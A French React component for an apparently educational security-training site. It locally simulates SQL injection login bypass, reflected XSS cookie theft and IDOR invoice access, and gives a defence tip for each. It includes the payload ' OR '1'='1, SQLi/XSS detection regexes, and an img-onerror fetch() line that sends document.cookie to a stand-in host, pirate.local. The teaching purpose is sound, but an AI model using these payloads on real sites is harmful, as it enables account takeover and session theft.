"use client";

// Simulateur sans inscription : trois mini-failles jouables (SQLi, XSS, IDOR)
// avec un inspecteur HTTP en direct. 100 % local — aucune requête réelle
// n'est envoyée, tout est simulé dans le navigateur.

import { useCallback, useState } from "react";
import Link from "next/link";
import {
  IconBrandChrome,
  IconAlertTriangle,
  IconCircleCheck,
  IconBulb,
  IconChevronRight,
  IconRefresh,
  IconTerminal2,
  IconLockOpen,
  IconSend,
  IconFileInvoice,
  IconArrowRight,
  IconShieldCheck,
} from "@tabler/icons-react";

type Onglet = "sqli" | "xss" | "idor";

interface EntreeJournal {
  methode: string;
  chemin: string;
  statut: number;
  commentaire: string;
}

const ONGLETS: { cle: Onglet; label: string; description: string }[] = [
  { cle: "sqli", label: "Injection SQL", description: "Contournement d'authentification" },
  { cle: "xss", label: "XSS réfléchie", description: "Exécution de script & vol de cookie" },
  { cle: "idor", label: "IDOR", description: "Accès à des factures par simple changement d'ID" },
];

const PATTERN_SQLI = /'(\s*(or|ou)\s+)|(--\s*$)|'\s*or\s*1\s*=\s*1/i;
const PATTERN_XSS = /<script|onerror|onload|javascript:|<img|<svg/i;

const FACTURES: Record<string, { titulaire: string; montant: string; date: string; objet: string }> = {
  "1042": {
    titulaire: "Vous (compte de démonstration)",
    montant: "89,90 €",
    date: "12/11/2026",
    objet: "Abonnement LogiCloud — formule Solo",
  },
  "1043": {
    titulaire: "Karim Benali",
    montant: "1 240,00 €",
    date: "04/11/2026",
    objet: "Migration serveurs — facture d'entreprise",
  },
  "1044": {
    titulaire: "Sofia Martin",
    montant: "349,00 €",
    date: "28/10/2026",
    objet: "Formation équipe — 5 licences",
  },
  "1045": {
    titulaire: "Amir Haddad",
    montant: "7 500,00 €",
    date: "21/10/2026",
    objet: "Consultation SecOps — prestation confidentielle",
  },
};

function StatutBadge({ statut }: { statut: number }) {
  const classe =
    statut >= 200 && statut < 300
      ? "text-[#6EE7B7] border-[rgba(16,185,129,0.5)] bg-[rgba(16,185,129,0.1)]"
      : statut === 401
        ? "text-[#FCD34D] border-[rgba(245,158,11,0.5)] bg-[rgba(245,158,11,0.1)]"
        : "text-[#FCA5A5] border-[rgba(239,68,68,0.5)] bg-[rgba(239,68,68,0.1)]";
  return (
    <span className={`font-mono text-[10px] font-bold border rounded px-1.5 py-0.5 ${classe}`}>
      {statut}
    </span>
  );
}

export default function SimulateurFailles() {
  const [onglet, setOnglet] = useState<Onglet>("sqli");
  const [journal, setJournal] = useState<EntreeJournal[]>([]);

  const journaliser = useCallback((entree: EntreeJournal) => {
    setJournal((pile) => [entree, ...pile].slice(0, 12));
  }, []);

  const reinitialiserJournal = useCallback(() => setJournal([]), []);

  return (
    <div className="grid gap-6 lg:grid-cols-[1fr_320px]">
      {/* Colonne principale : les 3 mini-failles */}
      <div className="space-y-5">
        {/* Sélecteur d'onglets */}
        <div className="grid grid-cols-3 gap-2 rounded-lg border border-border bg-surface p-2" role="tablist" aria-label="Choisir la faille">
          {ONGLETS.map(({ cle, label }) => (
            <button
              key={cle}
              type="button"
              role="tab"
              aria-selected={onglet === cle}
              onClick={() => setOnglet(cle)}
              className={`text-xs sm:text-sm font-semibold px-2 py-2.5 rounded-md transition-colors ${
                onglet === cle
                  ? "bg-primary text-primary-foreground"
                  : "text-muted-foreground hover:text-foreground"
              }`}
            >
              {label}
            </button>
          ))}
        </div>

        {onglet === "sqli" && (
          <PanneauSqli journaliser={journaliser} onChangement={reinitialiserJournal} />
        )}
        {onglet === "xss" && (
          <PanneauXss journaliser={journaliser} onChangement={reinitialiserJournal} />
        )}
        {onglet === "idor" && (
          <PanneauIdor journaliser={journaliser} onChangement={reinitialiserJournal} />
        )}
      </div>

      {/* Inspecteur HTTP en direct */}
      <aside className="lg:sticky lg:top-24 h-fit rounded-xl border-2 border-[#374151] bg-[#0B1220] overflow-hidden">
        <div className="flex items-center gap-2 px-4 py-2.5 bg-[#1F2937] border-b border-[#374151]">
          <IconTerminal2 size={15} stroke={1.8} className="text-[#9CA3AF]" />
          <h2 className="text-xs font-bold tracking-wider text-[#9CA3AF] uppercase">
            Inspecteur HTTP — temps réel
          </h2>
        </div>
        <div className="p-4 min-h-[220px] max-h-[420px] overflow-y-auto">
          {journal.length === 0 ? (
            <p className="text-xs text-[#6B7280] leading-relaxed">
              Aucune requête pour l&apos;instant. Interagissez avec un des trois scénarios : chaque
              action apparaîtra ici, comme dans l&apos;onglet Réseau des DevTools.
            </p>
          ) : (
            <ul className="space-y-2.5 font-mono text-[11px]">
              {journal.map((entree, index) => (
                <li key={`${entree.chemin}-${journal.length - index}`} className="leading-relaxed">
                  <span className="text-[#1769FF] font-bold">{entree.methode}</span>{" "}
                  <span className="text-[#D1D5DB] break-all">{entree.chemin}</span>{" "}
                  <StatutBadge statut={entree.statut} />
                  <p className="text-[#6B7280] mt-0.5 font-sans">{entree.commentaire}</p>
                </li>
              ))}
            </ul>
          )}
        </div>
        <p className="px-4 py-2.5 border-t border-[#374151] text-[10px] text-[#6B7280]">
          Simulation 100 % locale — aucune requête réseau n&apos;est envoyée.
        </p>
      </aside>
    </div>
  );
}

/* ---------------- Scénario 1 : Injection SQL ---------------- */

function PanneauSqli({
  journaliser,
  onChangement,
}: {
  journaliser: (entree: EntreeJournal) => void;
  onChangement: () => void;
}) {
  const [email, setEmail] = useState("");
  const [motDePasse, setMotDePasse] = useState("");
  const [etat, setEtat] = useState<"repos" | "echec" | "succes">("repos");
  const [indice, setIndice] = useState(false);

  const requete = `SELECT * FROM utilisateurs\n WHERE email = '${email || "(vide)"}'\n   AND motdepasse = '${motDePasse || "(vide)"}'`;

  const tester = () => {
    const payload = `${email} ${motDePasse}`;
    const succes = PATTERN_SQLI.test(payload);
    setEtat(succes ? "succes" : "echec");
    journaliser({
      methode: "POST",
      chemin: "/api/auth/connexion",
      statut: succes ? 200 : 401,
      commentaire: succes
        ? "Bypass réussi — session ADMIN ouverte sans mot de passe"
        : "Identifiants refusés — la faille n'a pas été déclenchée",
    });
  };

  const remplirPayload = () => {
    setEmail("' OR '1'='1");
    setMotDePasse("");
    setEtat("repos");
  };

  const reinitialiser = () => {
    setEmail("");
    setMotDePasse("");
    setEtat("repos");
    setIndice(false);
    onChangement();
  };

  return (
    <div className="rounded-xl border-2 border-[#374151] bg-[#111827] overflow-hidden">
      <div className="flex items-center gap-3 px-4 py-2.5 bg-[#1F2937] border-b border-[#374151]">
        <IconBrandChrome size={15} stroke={1.8} className="text-[#9CA3AF]" />
        <span className="flex-1 bg-[#111827] border border-[#374151] rounded px-2.5 py-1 text-[11px] text-[#9CA3AF] font-mono truncate">
          https://demo.faillelab.fr/portail/connexion
        </span>
        <span className="text-[10px] font-bold tracking-wider text-[#EF4444] border border-[#EF4444]/40 rounded px-1.5 py-0.5 bg-[rgba(239,68,68,0.15)]">
          DÉMO SÉCURISÉE
        </span>
      </div>

      <div className="p-5 sm:p-6 space-y-4">
        <p className="text-sm text-[#9CA3AF] leading-relaxed">
          Le portail factice <span className="text-white font-semibold">Orion Corp</span> construit
          sa requête SQL par concaténation. Objectif : ouvrir une session administrateur sans mot
          de passe.
        </p>

        <div className="grid sm:grid-cols-2 gap-3">
          <div>
            <label htmlFor="sim-sqli-email" className="block text-xs font-medium text-[#D1D5DB] mb-1.5">
              Adresse e-mail
            </label>
            <input
              id="sim-sqli-email"
              type="text"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              placeholder="admin@orion-corp.fr"
              className="w-full bg-[#111827] border border-[#374151] rounded-md px-3 py-2.5 text-sm text-white placeholder:text-[#6B7280] focus:outline-none focus:border-[#1769FF] font-mono"
              autoComplete="off"
            />
          </div>
          <div>
            <label htmlFor="sim-sqli-mdp" className="block text-xs font-medium text-[#D1D5DB] mb-1.5">
              Mot de passe
            </label>
            <input
              id="sim-sqli-mdp"
              type="text"
              value={motDePasse}
              onChange={(e) => setMotDePasse(e.target.value)}
              placeholder="peut rester vide…"
              className="w-full bg-[#111827] border border-[#374151] rounded-md px-3 py-2.5 text-sm text-white placeholder:text-[#6B7280] focus:outline-none focus:border-[#1769FF] font-mono"
              autoComplete="off"
            />
          </div>
        </div>

        <div className="flex flex-wrap gap-2">
          <button
            type="button"
            onClick={tester}
            className="inline-flex items-center gap-1.5 bg-[#1769FF] hover:bg-[#1254CC] text-white text-sm font-semibold px-4 py-2.5 rounded-md transition-colors"
          >
            Se connecter
            <IconChevronRight size={16} stroke={2} />
          </button>
          <button
            type="button"
            onClick={remplirPayload}
            className="inline-flex items-center gap-1.5 border border-[#EF4444]/60 text-[#FCA5A5] text-sm font-semibold px-3 py-2.5 rounded-md hover:bg-[rgba(239,68,68,0.12)] transition-colors"
          >
            <IconLockOpen size={15} stroke={1.8} />
            Remplir un payload d&apos;attaque
          </button>
          <button
            type="button"
            onClick={() => setIndice((v) => !v)}
            className="inline-flex items-center gap-1.5 text-[#9CA3AF] text-sm font-medium px-2 py-2.5 hover:text-white transition-colors"
          >
            <IconBulb size={16} stroke={1.8} className="text-[#F59E0B]" />
            Indice
          </button>
          <button
            type="button"
            onClick={reinitialiser}
            className="inline-flex items-center gap-1.5 border border-[#374151] text-[#D1D5DB] text-sm font-medium px-3 py-2.5 rounded-md hover:bg-[#1F2937] transition-colors"
          >
            <IconRefresh size={15} stroke={1.8} />
            Réinitialiser
          </button>
        </div>

        {indice && (
          <p className="text-xs text-[#FCD34D] bg-[rgba(245,158,11,0.1)] border border-[rgba(245,158,11,0.4)] rounded-md p-2.5 leading-relaxed">
            En SQL, une apostrophe ferme une chaîne. Que devient la condition si le champ e-mail
            vaut&nbsp;: <code className="font-mono text-white">&apos; OR &apos;1&apos;=&apos;1</code>&nbsp;?
          </p>
        )}

        {etat === "echec" && (
          <p className="flex items-center gap-2 text-sm text-[#FCA5A5] bg-[rgba(239,68,68,0.12)] border border-[rgba(239,68,68,0.45)] rounded-md p-2.5">
            <IconAlertTriangle size={16} stroke={1.8} />
            Identifiants incorrects — l&apos;attaque n&apos;a pas déclenché la faille.
          </p>
        )}
        {etat === "succes" && (
          <div className="rounded-md border border-[rgba(16,185,129,0.5)] bg-[rgba(16,185,129,0.1)] p-3 space-y-2">
            <p className="flex items-center gap-2 text-sm font-semibold text-[#6EE7B7]">
              <IconCircleCheck size={17} stroke={1.8} />
              Faille exploitée : session ADMIN ouverte sans mot de passe !
            </p>
            <pre className="text-[11px] font-mono text-[#D1D5DB] whitespace-pre-wrap leading-relaxed bg-[#0B1220] border border-[#374151] rounded p-2.5">
              {requete}
            </pre>
            <p className="text-xs text-[#D1D5DB]">
              La condition devient toujours vraie : l&apos;application a cru à une authentification
              légitime. Défense : requêtes préparées + validation des entrées.
            </p>
          </div>
        )}
      </div>
    </div>
  );
}

/* ---------------- Scénario 2 : XSS réfléchie ---------------- */

function PanneauXss({
  journaliser,
  onChangement,
}: {
  journaliser: (entree: EntreeJournal) => void;
  onChangement: () => void;
}) {
  const [commentaire, setCommentaire] = useState("");
  const [etat, setEtat] = useState<"repos" | "affiche" | "vole">("repos");
  const [indice, setIndice] = useState(false);

  const publier = () => {
    const pirate = PATTERN_XSS.test(commentaire);
    setEtat(pirate ? "vole" : "affiche");
    journaliser({
      methode: "POST",
      chemin: "/api/commentaires",
      statut: 200,
      commentaire: "Commentaire publié — affiché SANS échappement côté serveur",
    });
    if (pirate) {
      setTimeout(() => {
        journaliser({
          methode: "GET",
          chemin: "/voler?cookie=session=adm-9f2e; jeton_reset=r4v3n-77",
          statut: 200,
          commentaire: "document.cookie exfiltré vers le serveur de l'attaquant (simulé)",
        });
      }, 600);
    }
  };

  const reinitialiser = () => {
    setCommentaire("");
    setEtat("repos");
    setIndice(false);
    onChangement();
  };

  return (
    <div className="rounded-xl border-2 border-[#374151] bg-[#111827] overflow-hidden">
      <div className="flex items-center gap-3 px-4 py-2.5 bg-[#1F2937] border-b border-[#374151]">
        <IconBrandChrome size={15} stroke={1.8} className="text-[#9CA3AF]" />
        <span className="flex-1 bg-[#111827] border border-[#374151] rounded px-2.5 py-1 text-[11px] text-[#9CA3AF] font-mono truncate">
          https://blog.faillelab.local/article/42#commentaires
        </span>
        <span className="text-[10px] font-bold tracking-wider text-[#EF4444] border border-[#EF4444]/40 rounded px-1.5 py-0.5 bg-[rgba(239,68,68,0.15)]">
          DÉMO SÉCURISÉE
        </span>
      </div>

      <div className="p-5 sm:p-6 space-y-4">
        <p className="text-sm text-[#9CA3AF] leading-relaxed">
          Le blog <span className="text-white font-semibold">TechChronicle</span> réaffiche votre
          commentaire tel quel, sans échappement HTML. Objectif : injecter un script qui, chez la
          victime, envoie <code className="font-mono text-white text-xs">document.cookie</code> à
          l&apos;attaquant.
        </p>

        <div>
          <label htmlFor="sim-xss-champ" className="block text-xs font-medium text-[#D1D5DB] mb-1.5">
            Votre commentaire
          </label>
          <textarea
            id="sim-xss-champ"
            rows={3}
            value={commentaire}
            onChange={(e) => setCommentaire(e.target.value)}
            placeholder="Super article ! (ou un payload…)"
            className="w-full bg-[#111827] border border-[#374151] rounded-md px-3 py-2.5 text-sm text-white placeholder:text-[#6B7280] focus:outline-none focus:border-[#1769FF] font-mono resize-y"
          />
        </div>

        <div className="flex flex-wrap gap-2">
          <button
            type="button"
            onClick={publier}
            className="inline-flex items-center gap-1.5 bg-[#1769FF] hover:bg-[#1254CC] text-white text-sm font-semibold px-4 py-2.5 rounded-md transition-colors"
          >
            <IconSend size={15} stroke={1.8} />
            Publier le commentaire
          </button>
          <button
            type="button"
            onClick={() => setIndice((v) => !v)}
            className="inline-flex items-center gap-1.5 text-[#9CA3AF] text-sm font-medium px-2 py-2.5 hover:text-white transition-colors"
          >
            <IconBulb size={16} stroke={1.8} className="text-[#F59E0B]" />
            Indice
          </button>
          <button
            type="button"
            onClick={reinitialiser}
            className="inline-flex items-center gap-1.5 border border-[#374151] text-[#D1D5DB] text-sm font-medium px-3 py-2.5 rounded-md hover:bg-[#1F2937] transition-colors"
          >
            <IconRefresh size={15} stroke={1.8} />
            Réinitialiser
          </button>
        </div>

        {indice && (
          <p className="text-xs text-[#FCD34D] bg-[rgba(245,158,11,0.1)] border border-[rgba(245,158,11,0.4)] rounded-md p-2.5 leading-relaxed">
            Si le HTML n&apos;est pas échappé, une balise{" "}
            <code className="font-mono text-white">&lt;img src=x onerror=…&gt;</code> s&apos;exécute
            chez chaque lecteur. Que peut-on lire avec{" "}
            <code className="font-mono text-white">document.cookie</code>&nbsp;?
          </p>
        )}

        {etat !== "repos" && (
          <div className="space-y-3">
            <p className="text-xs font-bold tracking-wider uppercase text-[#9CA3AF]">
              Fil des commentaires — rendu par le navigateur de la victime
            </p>
            <div className="rounded-md border border-[#374151] bg-[#0B1220] p-3 space-y-2">
              <p className="text-xs text-[#D1D5DB]">
                <span className="font-bold text-[#1769FF]">Lecteur #1</span> · Super article !
              </p>
              {etat === "affiche" ? (
                <p className="text-xs text-[#D1D5DB]">
                  <span className="font-bold text-[#1769FF]">Vous</span> · {commentaire}
                </p>
              ) : (
                <div className="rounded border border-[rgba(239,68,68,0.5)] bg-[rgba(239,68,68,0.12)] p-2.5 space-y-1.5">
                  <p className="flex items-center gap-1.5 text-xs font-semibold text-[#FCA5A5]">
                    <IconAlertTriangle size={14} stroke={1.8} />
                    Script exécuté chez la victime (simulation) — rien n&apos;est réellement exécuté ici
                  </p>
                  <p className="text-[11px] font-mono text-[#9CA3AF] leading-relaxed break-all">
                    &lt;img src=x onerror=&quot;fetch(&apos;https://pirate.local/voler?cookie=&apos;+document.cookie)&quot;&gt;
                  </p>
                  <p className="text-[11px] font-mono text-[#6EE7B7]">
                    → document.cookie = &quot;session=adm-9f2e; jeton_reset=r4v3n-77&quot;
                  </p>
                  <p className="text-[11px] font-mono text-[#6EE7B7]">
                    → GET https://pirate.local/voler?cookie=session=adm-9f2e;… 200 OK
                  </p>
                  <p className="text-xs text-[#D1D5DB] pt-1">
                    Défense : échappement contextuel à l&apos;affichage + CSP interdisant les scripts
                    inline.
                  </p>
                </div>
              )}
            </div>
          </div>
        )}
      </div>
    </div>
  );
}

/* ---------------- Scénario 3 : IDOR ---------------- */

function PanneauIdor({
  journaliser,
  onChangement,
}: {
  journaliser: (entree: EntreeJournal) => void;
  onChangement: () => void;
}) {
  const [identifiant, setIdentifiant] = useState("1042");
  const [chargee, setChargee] = useState(false);
  const [indice, setIndice] = useState(false);

  const facture = FACTURES[identifiant];
  const estLaVotre = identifiant === "1042";

  const charger = () => {
    setChargee(true);
    journaliser({
      methode: "GET",
      chemin: `/api/factures/${identifiant || "…"}`,
      statut: facture ? 200 : 404,
      commentaire: facture
        ? estLaVotre
          ? "Votre facture — accès légitime"
          : `Facture de ${facture.titulaire} renvoyée — AUCUN contrôle d'autorisation (IDOR !)`
        : "Facture inexistante",
    });
  };

  const reinitialiser = () => {
    setIdentifiant("1042");
    setChargee(false);
    setIndice(false);
    onChangement();
  };

  return (
    <div className="rounded-xl border-2 border-[#374151] bg-[#111827] overflow-hidden">
      <div className="flex items-center gap-3 px-4 py-2.5 bg-[#1F2937] border-b border-[#374151]">
        <IconBrandChrome size={15} stroke={1.8} className="text-[#9CA3AF]" />
        <span className="flex-1 bg-[#111827] border border-[#374151] rounded px-2.5 py-1 text-[11px] text-[#9CA3AF] font-mono truncate flex items-center">
          https://logiconat.local/factures/
          <input
            type="text"
            value={identifiant}
            onChange={(e) => {
              setIdentifiant(e.target.value);
              setChargee(false);
            }}
            aria-label="Identifiant de la facture dans l'URL"
            className="w-16 bg-transparent border-b border-[#EF4444]/60 text-[#FCA5A5] focus:outline-none font-mono"
          />
        </span>
        <span className="text-[10px] font-bold tracking-wider text-[#EF4444] border border-[#EF4444]/40 rounded px-1.5 py-0.5 bg-[rgba(239,68,68,0.15)]">
          DÉMO SÉCURISÉE
        </span>
      </div>

      <div className="p-5 sm:p-6 space-y-4">
        <p className="text-sm text-[#9CA3AF] leading-relaxed">
          Portail de factures <span className="text-white font-semibold">LogiCloud</span> : la
          facture <span className="font-mono text-white">1042</span> est la vôtre. Le serveur ne
          vérifie jamais à QUI appartient l&apos;identifiant demandé. Objectif : lire la facture
          d&apos;un autre client en changeant simplement le nombre (essayez 1043, 1044, 1045).
        </p>

        <div className="flex flex-wrap gap-2">
          <button
            type="button"
            onClick={charger}
            className="inline-flex items-center gap-1.5 bg-[#1769FF] hover:bg-[#1254CC] text-white text-sm font-semibold px-4 py-2.5 rounded-md transition-colors"
          >
            <IconFileInvoice size={15} stroke={1.8} />
            Charger la facture
          </button>
          <button
            type="button"
            onClick={() => setIndice((v) => !v)}
            className="inline-flex items-center gap-1.5 text-[#9CA3AF] text-sm font-medium px-2 py-2.5 hover:text-white transition-colors"
          >
            <IconBulb size={16} stroke={1.8} className="text-[#F59E0B]" />
            Indice
          </button>
          <button
            type="button"
            onClick={reinitialiser}
            className="inline-flex items-center gap-1.5 border border-[#374151] text-[#D1D5DB] text-sm font-medium px-3 py-2.5 rounded-md hover:bg-[#1F2937] transition-colors"
          >
            <IconRefresh size={15} stroke={1.8} />
            Réinitialiser
          </button>
        </div>

        {indice && (
          <p className="text-xs text-[#FCD34D] bg-[rgba(245,158,11,0.1)] border border-[rgba(245,158,11,0.4)] rounded-md p-2.5 leading-relaxed">
            Les identifiants se suivent : 1042, 1043, 1044… Si le serveur ne vérifie pas le
            propriétaire de la ressource, que se passe-t-il quand vous demandez 1043&nbsp;?
          </p>
        )}

        {chargee && (
          <div
            className={`rounded-md border p-3.5 space-y-2 ${
              !facture
                ? "border-[rgba(239,68,68,0.5)] bg-[rgba(239,68,68,0.12)]"
                : estLaVotre
                  ? "border-[rgba(16,185,129,0.5)] bg-[rgba(16,185,129,0.1)]"
                  : "border-[rgba(245,158,11,0.55)] bg-[rgba(245,158,11,0.12)]"
            }`}
          >
            {!facture ? (
              <p className="flex items-center gap-2 text-sm text-[#FCA5A5]">
                <IconAlertTriangle size={16} stroke={1.8} />
                404 — aucune facture n&apos;existe avec l&apos;identifiant {identifiant || "(vide)"}.
              </p>
            ) : estLaVotre ? (
              <>
                <p className="flex items-center gap-2 text-sm font-semibold text-[#6EE7B7]">
                  <IconCircleCheck size={17} stroke={1.8} />
                  Votre facture #{identifiant} — accès légitime (200 OK)
                </p>
                <FactureVue titre={facture.titulaire} montant={facture.montant} date={facture.date} objet={facture.objet} />
              </>
            ) : (
              <>
                <p className="flex items-center gap-2 text-sm font-semibold text-[#FCD34D]">
                  <IconAlertTriangle size={16} stroke={1.8} />
                  Faille IDOR exploitée : vous lisez la facture de {facture.titulaire} — le serveur
                  n&apos;a vérifié ni propriétaire ni rôle.
                </p>
                <FactureVue titre={facture.titulaire} montant={facture.montant} date={facture.date} objet={facture.objet} />
                <p className="text-xs text-[#D1D5DB]">
                  Défense : contrôle d&apos;autorisation côté serveur à chaque requête
                  (facture.userId === session.userId), identifiants non prévisibles (UUID).
                </p>
              </>
            )}
          </div>
        )}
      </div>
    </div>
  );
}

function FactureVue({
  titre,
  montant,
  date,
  objet,
}: {
  titre: string;
  montant: string;
  date: string;
  objet: string;
}) {
  return (
    <dl className="rounded border border-[#374151] bg-[#0B1220] p-3 grid grid-cols-[auto_1fr] gap-x-4 gap-y-1.5 text-xs font-mono">
      <dt className="text-[#6B7280]">Titulaire</dt>
      <dd className="text-[#D1D5DB]">{titre}</dd>
      <dt className="text-[#6B7280]">Objet</dt>
      <dd className="text-[#D1D5DB]">{objet}</dd>
      <dt className="text-[#6B7280]">Montant</dt>
      <dd className="text-[#D1D5DB]">{montant}</dd>
      <dt className="text-[#6B7280]">Date</dt>
      <dd className="text-[#D1D5DB]">{date}</dd>
    </dl>
  );
}

/* Bloc d'appel à l'action réutilisé par la page */
export function AppelInscriptionSimulateur() {
  return (
    <div className="mt-10 rounded-xl border-2 border-primary bg-surface px-6 py-8 sm:px-10 text-center">
      <IconShieldCheck size={34} stroke={1.5} className="text-primary mx-auto mb-4" />
      <h2 className="text-2xl sm:text-3xl font-extrabold tracking-tight">
        Vous avez trouvé les failles. <span className="text-primary">Apprenez à les corriger.</span>
      </h2>
      <p className="mt-3 text-muted-foreground max-w-2xl mx-auto leading-relaxed">
        Le compte gratuit débloque le <strong>Défense mode</strong> : corrigez le code vulnérable
        dans l&apos;éditeur Monaco, validez votre correctif par une batterie de tests, et dialoguez
        avec le tuteur IA Groq qui explique chaque payload ligne par ligne.
      </p>
      <div className="mt-6 flex flex-wrap items-center justify-center gap-3">
        <Link
          href="/inscription"
          className="inline-flex items-center gap-2 bg-primary hover:bg-primary-hover text-primary-foreground font-semibold px-6 py-3.5 rounded-md transition-colors"
        >
          Créer mon compte gratuit
          <IconArrowRight size={17} stroke={2} />
        </Link>
        <Link
          href="/catalogue"
          className="inline-flex items-center gap-2 border border-border font-semibold px-6 py-3.5 rounded-md hover:bg-background transition-colors"
        >
          Voir le catalogue des labs
        </Link>
      </div>
    </div>
  );
}
